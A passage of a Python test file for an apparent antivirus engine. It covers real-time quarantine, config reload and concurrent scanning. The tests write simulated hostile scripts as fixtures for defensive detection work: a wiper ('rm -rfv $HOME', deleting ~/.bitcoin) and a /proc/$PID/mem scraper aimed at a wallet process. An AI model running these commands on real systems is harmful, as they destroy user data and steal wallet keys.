            quarantined = False
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None and not evil.exists():
                    quarantined = True
                    break

            assert quarantined, (
                "auto-scan detectou mas não quarentenou automaticamente o "
                "dropper LD_PRELOAD (shell, não ELF) via monitor em tempo real"
            )
            assert match.level.value == "CRITICAL"

            active = engine.quarantine.list_active()
            assert any(e.original_path == str(evil) for e in active)
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_wiper_quarantined_routine_cleanup_left_alone(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária,
        2026-09-20): dropa num diretório monitorado de verdade um script de
        limpeza de build (benigno) e depois um wiper que apaga $HOME e a
        wallet local.

        Achado desta rodada (H010): a regex antiga era `rm\\s+-[rf]{1,2}\\s+/`
        — disparava crítico (e auto-quarentena) em `rm -rf /tmp/build` e
        `rm -f x.pid`, e deixava passar `$HOME`, `~`, `--no-preserve-root`,
        `-rfv`, `-r -f`."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            cleanup = watched / "cleanup.sh"
            cleanup.write_bytes(
                b"#!/bin/bash\n"
                b"rm -rf /tmp/build /var/cache/myapp\n"
                b"rm -f /tmp/app.pid\n"
            )
            await asyncio.sleep(0.3)
            wiper = watched / "wipe.sh"
            wiper.write_bytes(
                b"#!/bin/bash\n"
                b"rm -rfv $HOME\n"
                b"rm -r -f ~/.bitcoin\n"
            )

            quarantined = False
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(wiper)), None)
                if match is not None and not wiper.exists():
                    quarantined = True
                    break

            assert quarantined, (
                "wiper (rm -rfv $HOME) não foi detectado e quarentenado via "
                "monitor em tempo real"
            )
            assert match.level.value == "CRITICAL"

            await asyncio.sleep(0.5)
            assert cleanup.exists(), "script de limpeza benigno foi quarentenado (falso-positivo H010)"
            # tmp_path fica em /tmp, então H002 (script em dir suspeito,
            # severidade "alto", sem auto-quarentena) pode legitimamente
            # marcar o arquivo — o que não pode aparecer é H010 como motivo.
            entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
            cleanup_msgs = [e.message for e in entries if e.file_path == str(cleanup)]
            assert not any("destrutivo" in m.lower() for m in cleanup_msgs), cleanup_msgs
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_proc_pid_mem_scraper_auto_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária,
        2026-09-19): dropa um scraper que lê /proc/$PID/mem do processo de
        uma wallet CLI pra extrair chave da memória, num diretório
        monitorado de verdade.

        Achado desta rodada: a regex de H015 só casava /proc/self/mem e
        /proc/<PID literal>/mem — o scraper real usa PID como variável
        ($PID, ${pid}, f-string), então passava batido pelas 23 regras."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            evil = watched / "scrape.sh"
            evil.write_bytes(
                b"#!/bin/bash\n"
                b"PID=$(pgrep wallet-cli)\n"
                b"dd if=/proc/$PID/mem bs=1M count=64 2>/dev/null > /dev/null\n"
            )

            quarantined = False
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None and not evil.exists():
                    quarantined = True
                    break

            assert quarantined, (
                "auto-scan detectou mas não quarentenou automaticamente o "
                "scraper de /proc/$PID/mem via monitor em tempo real"
            )
            assert match.level.value == "CRITICAL"

            active = engine.quarantine.list_active()
            assert any(e.original_path == str(evil) for e in active)
        finally:
            await engine.stop()


class TestEngineReload:
    """EKEngine.reload / SIGHUP (2026-11-09)."""

    @staticmethod
    def _write(path: Path, canaries: list[str], extra: str = "", mode: int = 0o600) -> None:
        s = "monitor:\n  canary_paths:\n" + "".join(f"    - {c}\n" for c in canaries) if canaries else "monitor: {}\n"
        path.write_text(s + extra)
        os.chmod(path, mode)

    @staticmethod
    def _engine(path: Path):
        from unittest.mock import MagicMock
        cfg = ConfigManager(path).load()
        eng = EKEngine(cfg)
        eng.monitor = MagicMock()
        eng.monitor.reload_canaries.side_effect = lambda p: {"added": list(p), "removed": []}
        return eng

    def test_reload_applies_canaries(self, tmp_path: Path) -> None:
        cp = tmp_path / "config.yaml"
        self._write(cp, [])
        eng = self._engine(cp)
        self._write(cp, ["/x/isca"])
        r = eng.reload()
        assert r["applied"] and r["restart_required"] == []
        eng.monitor.reload_canaries.assert_called_once_with(["/x/isca"])
        assert eng.config.get("monitor.canary_paths") == ["/x/isca"]

    def test_reload_rejects_tampered_config_and_keeps_canaries(self, tmp_path: Path, caplog) -> None:
        cp = tmp_path / "config.yaml"
        self._write(cp, ["/x/isca"])
        eng = self._engine(cp)
        self._write(cp, [], mode=0o666)
        with caplog.at_level("CRITICAL"):
            r = eng.reload()
        assert r["applied"] is False and r["reason"] == "rejected"
        eng.monitor.reload_canaries.assert_not_called()
        assert eng.config.get("monitor.canary_paths") == ["/x/isca"]
        assert any("Reload recusado" in m for m in caplog.messages)

    def test_reload_lists_sections_needing_restart(self, tmp_path: Path) -> None:
        cp = tmp_path / "config.yaml"
        self._write(cp, [])
        eng = self._engine(cp)
        self._write(cp, ["/x/isca"], extra="scanner:\n  max_file_size_mb: 7\n")
        r = eng.reload()
        assert r["applied"] and r["restart_required"] == ["scanner"]
        assert eng.config.get("scanner.max_file_size_mb") != 7

    def test_sighup_handler_does_not_raise(self, tmp_path: Path) -> None:
        cp = tmp_path / "config.yaml"
        self._write(cp, [])
        eng = self._engine(cp)
        eng.monitor.reload_canaries.side_effect = RuntimeError("boom")
        eng._handle_reload_signal()  # loga, não derruba o loop

    @pytest.mark.asyncio
    async def test_start_installs_sighup_handler(self, tmp_path: Path) -> None:
        import signal
        from unittest.mock import AsyncMock, patch
        cp = tmp_path / "config.yaml"
        self._write(cp, [])
        eng = EKEngine(ConfigManager(cp).load())
        with patch.object(EKEngine, "_init_logs", AsyncMock()), \
             patch.object(EKEngine, "_init_auth", AsyncMock()), \
             patch.object(EKEngine, "_init_exceptions", AsyncMock()), \
             patch.object(EKEngine, "_init_monitor", AsyncMock()), \
             patch.object(EKEngine, "_init_quarantine", AsyncMock()), \
             patch.object(EKEngine, "_init_heuristics", AsyncMock()), \
             patch.object(EKEngine, "_init_scanner", AsyncMock()), \
             patch.object(EKEngine, "_init_updater", AsyncMock()):
            await eng.start()
        try:
            # Handler Python próprio (não mais loop.add_signal_handler:
            # ver tests/test_engine_signals.py, sinal perdido com pipe cheio).
            h = signal.getsignal(signal.SIGHUP)
            assert getattr(h, "args", None) == (eng._handle_reload_signal,)
        finally:
            await eng.stop()
        assert signal.getsignal(signal.SIGHUP) is not h


# ---------------------------------------------------------------------------
# Auto-scan concorrente (2026-11-18): o dispatch não espera cada scan em série
# ---------------------------------------------------------------------------

class _BlockingScanner:
    """scan_file bloqueia até `release()`; registra chamadas e pico de concorrência."""

    def __init__(self) -> None:
        import threading
        self._lock = threading.Lock()
        self.gate = threading.Event()
        self.calls: list[tuple[str, object]] = []
        self.active = 0
        self.peak = 0

    def scan_file(self, path, heuristic_rules=None):  # noqa: ANN001
        with self._lock:
            self.calls.append((str(path), heuristic_rules))
            self.active += 1
            self.peak = max(self.peak, self.active)
        self.gate.wait(10)
        with self._lock:
            self.active -= 1


async def _until(cond, timeout: float = 5.0) -> None:  # noqa: ANN001
    loop = asyncio.get_running_loop()
    end = loop.time() + timeout
    while not cond():
        if loop.time() > end:
            raise AssertionError("condição não atingida")
        await asyncio.sleep(0.01)


class TestAutoScanConcurrent:
    def _engine(self, cfg: ConfigManager, n: int = 4) -> tuple[EKEngine, _BlockingScanner]:
        cfg.set("monitor.auto_scan_concurrency", n)
        engine = EKEngine(cfg)
        engine.scanner = _BlockingScanner()
        return engine, engine.scanner

    def _ev(self, tmp_path: Path, name: str, kind=None):  # noqa: ANN001
        from ekprotection.monitor.events import FileEvent, FileEventKind
        p = tmp_path / name
        if not p.exists():
            p.write_text("#!/bin/sh\necho oi\n")
        return FileEvent(kind=kind or FileEventKind.CLOSED, path=str(p))

    @pytest.mark.asyncio
    async def test_bg_callback_does_not_wait_scan(self, cfg: ConfigManager, tmp_path: Path) -> None:
        engine, sc = self._engine(cfg)
        await asyncio.wait_for(
            engine._on_monitor_event_auto_scan_bg(self._ev(tmp_path, "a.sh")), timeout=1.0)
        await _until(lambda: len(sc.calls) == 1)
        assert sc.active == 1          # scan ainda em voo e o callback já voltou
        sc.gate.set()
        await engine._drain_auto_scans(5)
        assert not engine._scan_inflight

    @pytest.mark.asyncio
    async def test_scans_run_in_parallel_up_to_limit(self, cfg: ConfigManager, tmp_path: Path) -> None:
        engine, sc = self._engine(cfg, n=3)
        for i in range(3):
            await engine._on_monitor_event_auto_scan_bg(self._ev(tmp_path, f"p{i}.sh"))
        await _until(lambda: sc.active == 3)
        # 4º: sem vaga no semáforo, o callback (e portanto o dispatch) espera.
        fourth = asyncio.ensure_future(
            engine._on_monitor_event_auto_scan_bg(self._ev(tmp_path, "p3.sh")))
        await asyncio.sleep(0.2)
        assert not fourth.done() and len(sc.calls) == 3
        sc.gate.set()
        await asyncio.wait_for(fourth, 5)
        await engine._drain_auto_scans(5)
        assert len(sc.calls) == 4 and sc.peak == 3

    @pytest.mark.asyncio
    async def test_same_path_coalesced_into_one_rescan(self, cfg: ConfigManager, tmp_path: Path) -> None:
        from ekprotection.monitor.events import FileEventKind
        engine, sc = self._engine(cfg)
        await engine._on_monitor_event_auto_scan_bg(self._ev(tmp_path, "x.sh", FileEventKind.CREATED))
        await _until(lambda: len(sc.calls) == 1)
        for _ in range(5):   # CLOSED/MOVED do mesmo path durante o scan
            await engine._on_monitor_event_auto_scan_bg(self._ev(tmp_path, "x.sh"))
        assert len(sc.calls) == 1      # nunca 2 scans do mesmo path ao mesmo tempo
        sc.gate.set()
        await engine._drain_auto_scans(5)
        assert [c[0] for c in sc.calls] == [str(tmp_path / "x.sh")] * 2
        assert sc.peak == 1

    @pytest.mark.asyncio
    async def test_rescan_merges_rules_full_wins(self, cfg: ConfigManager, tmp_path: Path) -> None:
        from ekprotection.heuristics.rules import CONFIG_AUTOSCAN_RULES
        engine, sc = self._engine(cfg)
        # config.json: só H024. Durante o scan vira ELF? Não precisa: um evento
        # de rescan "completo" (None) ganha de um parcial.
        # Sem shebang: com `#!` o arquivo passa a rodar todas as regras.
        (tmp_path / "c.json").write_text("{}")
        cfg_ev = self._ev(tmp_path, "c.json")
        await engine._on_monitor_event_auto_scan_bg(cfg_ev)
        await _until(lambda: len(sc.calls) == 1)
        assert sc.calls[0][1] == CONFIG_AUTOSCAN_RULES
        engine._scan_inflight[cfg_ev.path] = CONFIG_AUTOSCAN_RULES
        (tmp_path / "c.json").write_bytes(b"\x7fELF" + b"\0" * 60)   # agora é ELF disfarçado
        await engine._on_monitor_event_auto_scan_bg(cfg_ev)
        sc.gate.set()
        await engine._drain_auto_scans(5)
        assert sc.calls[1] == (cfg_ev.path, None)

    @pytest.mark.asyncio
    async def test_wait_mode_returns_after_scan(self, cfg: ConfigManager, tmp_path: Path) -> None:
        engine, sc = self._engine(cfg)
        sc.gate.set()
        await engine._on_monitor_event_auto_scan(self._ev(tmp_path, "w.sh"))
        assert len(sc.calls) == 1 and sc.active == 0 and not engine._scan_tasks

    @pytest.mark.asyncio
    async def test_scanner_error_frees_slot_and_path(self, cfg: ConfigManager, tmp_path: Path) -> None:
        engine, _ = self._engine(cfg, n=1)

        class Boom:
            n = 0
            def scan_file(self, path, heuristic_rules=None):  # noqa: ANN001
                Boom.n += 1
                raise RuntimeError("falha")
        engine.scanner = Boom()
        for name in ("e1.sh", "e2.sh", "e1.sh"):
            await asyncio.wait_for(engine._on_monitor_event_auto_scan(self._ev(tmp_path, name)), 2)
        assert Boom.n == 3 and not engine._scan_inflight

    @pytest.mark.asyncio
    async def test_stop_waits_inflight_scan_before_closing(
        self, cfg: ConfigManager, tmp_path: Path,
    ) -> None:
        engine = EKEngine(cfg)
        await engine.start()
        sc = _BlockingScanner()
        engine.scanner = sc
        closed_while_scanning: list[bool] = []
        real_close = engine.quarantine.close if engine.quarantine else None

        def spy_close() -> None:
            closed_while_scanning.append(sc.active > 0)
            if real_close:
                real_close()
        if engine.quarantine:
            engine.quarantine.close = spy_close
        await engine._on_monitor_event_auto_scan_bg(self._ev(tmp_path, "s.sh"))
        await _until(lambda: sc.active == 1)
        loop = asyncio.get_running_loop()
        loop.call_later(0.3, sc.gate.set)
        await engine.stop()
        assert sc.active == 0
        assert closed_while_scanning in ([False], [])
